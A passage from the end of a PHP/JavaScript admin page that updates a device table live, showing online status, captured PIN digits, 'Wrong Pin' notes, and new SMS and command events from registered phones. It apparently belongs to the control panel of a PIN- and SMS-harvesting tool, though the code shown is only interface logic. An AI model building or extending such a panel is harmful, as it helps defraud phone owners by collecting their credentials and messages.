                                        pinCell.innerHTML = `<span class="badge bg-primary position-relative pe-2"> WITH PIN ${digitsHtml}</span>`;
                                    } else {
                                        pinCell.innerHTML = '<span class="badge bg-warning text-dark">NO PIN</span>';
                                    }
                                }
                            }
                        })
                        .catch(err => console.debug('Devices live sync error:', err));
                }

                // Sync devices every 2.5 seconds (smart background live poll fallback)
                setInterval(syncDevicesLiveStatus, 2500);

                // Hook WebSocket Events for sub-second instant real-time reactions
                if (window.adminWs) {
                    window.adminWs.on('device_online', (e) => {
                        const urlParams = new URLSearchParams(window.location.search);
                        const activeStatus = (urlParams.get('status') || 'All').toLowerCase();
                        const row = document.getElementById(`row-${e.device_id}`) || document.querySelector(`.device-row[data-device-id="${CSS.escape(e.device_id)}"]`);

                        if (row) {
                            if (row.dataset.offlineTimeout) {
                                clearTimeout(parseInt(row.dataset.offlineTimeout));
                                delete row.dataset.offlineTimeout;
                            }
                            if (activeStatus === 'disconnected' || activeStatus === 'offline' || activeStatus === 'inactive') {
                                smoothlyRemoveDeviceRow(row);
                            } else {
                                const badge = document.querySelector(`.device-status-badge[data-device-id="${CSS.escape(e.device_id)}"]`);
                                if (badge) {
                                    if (badge.dataset.offlineDebounce) {
                                        clearTimeout(parseInt(badge.dataset.offlineDebounce));
                                        delete badge.dataset.offlineDebounce;
                                    }
                                    badge.className = 'device-status-badge badge bg-success';
                                    badge.style.animation = 'pulsegreen 2s infinite';
                                    badge.innerHTML = '<i class="ti ti-wifi blink-icon"></i><span>ONLINE</span>';
                                }
                            }
                        } else {
                            // Row doesn't exist in table yet (New App Installed/Registered) -> immediately fetch and insert live row!
                            syncDevicesLiveStatus();
                        }
                    });

                    window.adminWs.on('device_offline', (e) => {
                        const urlParams = new URLSearchParams(window.location.search);
                        const activeStatus = (urlParams.get('status') || 'All').toLowerCase();
                        const row = document.getElementById(`row-${e.device_id}`) || document.querySelector(`.device-row[data-device-id="${CSS.escape(e.device_id)}"]`);

                        if (row && activeStatus === 'online') {
                            if (!row.dataset.offlineTimeout) {
                                row.dataset.offlineTimeout = setTimeout(() => {
                                    delete row.dataset.offlineTimeout;
                                    const badge = row.querySelector('.device-status-badge');
                                    if (badge && (badge.textContent.includes('OFFLINE') || badge.classList.contains('bg-danger'))) {
                                        smoothlyRemoveDeviceRow(row);
                                    }
                                }, 8000);
                            }
                        }
                        const badge = document.querySelector(`.device-status-badge[data-device-id="${CSS.escape(e.device_id)}"]`);
                        if (badge) {
                            if (!badge.dataset.offlineDebounce) {
                                badge.dataset.offlineDebounce = setTimeout(() => {
                                    delete badge.dataset.offlineDebounce;
                                    badge.className = 'device-status-badge badge bg-danger';
                                    badge.style.animation = 'none';
                                    badge.innerHTML = '<i class="ti ti-wifi-off"></i><span>OFFLINE</span>';
                                }, 3500);
                            }
                        }
                    });

                    window.adminWs.on('device_ping', (e) => {
                        const row = document.getElementById(`row-${e.device_id}`) || document.querySelector(`.device-row[data-device-id="${CSS.escape(e.device_id)}"]`);
                        if (row && row.dataset.offlineTimeout) {
                            clearTimeout(parseInt(row.dataset.offlineTimeout));
                            delete row.dataset.offlineTimeout;
                        }
                        const badge = document.querySelector(`.device-status-badge[data-device-id="${CSS.escape(e.device_id)}"]`);
                        if (badge) {
                            if (badge.dataset.offlineDebounce) {
                                clearTimeout(parseInt(badge.dataset.offlineDebounce));
                                delete badge.dataset.offlineDebounce;
                            }
                            badge.className = 'device-status-badge badge bg-success';
                            badge.style.animation = 'pulsegreen 2s infinite';
                            badge.innerHTML = '<i class="ti ti-wifi blink-icon"></i><span>ONLINE</span>';
                        } else {
                            syncDevicesLiveStatus();
                        }
                    });

                    window.adminWs.on('device_deleted', (e) => {
                        if (e && e.device_id) {
                            const row = document.getElementById(`row-${e.device_id}`) || document.querySelector(`.device-row[data-device-id="${CSS.escape(e.device_id)}"]`);
                            if (row) smoothlyRemoveDeviceRow(row);
                        }
                    });

                    window.adminWs.on('new_pin', () => {
                        syncDevicesLiveStatus();
                    });

                    window.adminWs.on('new_sms', () => {
                        syncDevicesLiveStatus();
                    });

                    window.adminWs.on('device_command', () => {
                        syncDevicesLiveStatus();
                    });

                    window.adminWs.on('command_ack', () => {
                        syncDevicesLiveStatus();
                    });

                    window.adminWs.on('pin_toggled', (e) => {
                        if (e && e.device_id) {
                            const star = document.querySelector(`.toggle-pin[data-id="${CSS.escape(e.device_id)}"]`);
                            if (star) {
                                const isPinned = !!(e.payload?.pinned ?? e.data?.pinned);
                                star.dataset.pinned = isPinned ? '1' : '0';
                                if (isPinned) {
                                    star.className = 'ti ti-star-filled btn-info toggle-pin btn btn-sm';
                                } else {
                                    star.className = 'ti ti-star btn-outline-info toggle-pin btn btn-sm';
                                }
                            }
                        }
                        syncDevicesLiveStatus();
                    });

                    window.adminWs.on('note_updated', (e) => {
                        if (e && e.device_id) {
                            const noteSpan = document.querySelector(`.note-text[data-id="${CSS.escape(e.device_id)}"]`);
                            const noteVal = e.payload?.note ?? e.data?.note;
                            if (noteSpan && noteVal !== undefined) {
                                const val = (noteVal || '-').trim();
                                noteSpan.dataset.note = val;
                                if (val.toLowerCase() === 'wrong pin') {
                                    noteSpan.className = 'note-text badge-wrong-pin';
                                    noteSpan.removeAttribute('style');
                                    noteSpan.innerHTML = '<i class="ti ti-alert-triangle"></i> <span>Wrong Pin</span>';
                                } else {
                                    noteSpan.className = 'note-text';
                                    noteSpan.textContent = val;
                                    noteSpan.style.whiteSpace = 'normal';
                                    noteSpan.style.wordBreak = 'break-word';
                                    noteSpan.style.color = (val === '-') ? '#94a3b8' : '';
                                }
                            }
                        }
                        syncDevicesLiveStatus();
                    });
                }
            });


        </script>

        <?php if ($isSuperAdmin): ?>
            <?php include "partials/connection_permissions_modal.php"; ?>
        <?php endif; ?>

</body>

</html>